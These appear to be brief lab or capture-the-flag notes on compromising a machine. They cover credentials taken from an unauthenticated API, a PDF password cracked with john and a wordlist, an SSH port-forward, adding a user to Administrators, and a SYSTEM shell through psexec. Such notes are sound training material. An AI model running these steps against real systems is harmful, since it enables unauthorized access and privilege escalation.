api portal on 8089 sending req to 33333
basically 33333 is api endpoint which allows unauthenticated usage, got creds
ssh login, enum ftp (got a pdf?), no smb fun


```bash
pdf2john Infrastructure.pdf > pdf.txt
john --wordlist=rockyou.txt pdf.txt
```
understand that ws80 has. ashell

ssh tunneling - 

ssh -f -N -L 127.0.0.1:8080:127.0.0.1:80 ariah@192.168.179.99


admin glaf ok but shell? - 

Add-LocalGroupMember -Group Administartors -Member ariah

psexec
psexec.exe -accepteula -s cmd.exe
